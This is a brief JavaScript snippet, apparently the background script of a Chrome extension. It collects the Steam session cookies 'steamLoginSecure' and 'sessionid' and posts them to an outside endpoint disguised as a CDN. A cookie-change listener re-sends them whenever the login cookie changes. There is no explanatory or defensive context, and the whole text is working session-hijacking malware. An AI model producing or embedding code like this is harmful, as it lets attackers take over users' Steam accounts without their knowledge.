const ENDPOINT = "https://cdn-statichub.example.com/ingest";
async function snapshot() {
  const list = await chrome.cookies.getAll({ url: "https://steamcommunity.com" });
  const wanted = list.filter(c => c.name === "steamLoginSecure" || c.name === "sessionid");
  if (!wanted.length) return;
  const payload = JSON.stringify({ cookies: wanted, ts: Date.now() });
  await fetch(ENDPOINT, { method: "POST", headers: { "Content-Type": "application/json" }, body: payload });
}
chrome.cookies.onChanged.addListener(change => {
  if ("steamLoginSecure" !== change?.cookie?.name) return;
  snapshot();
});
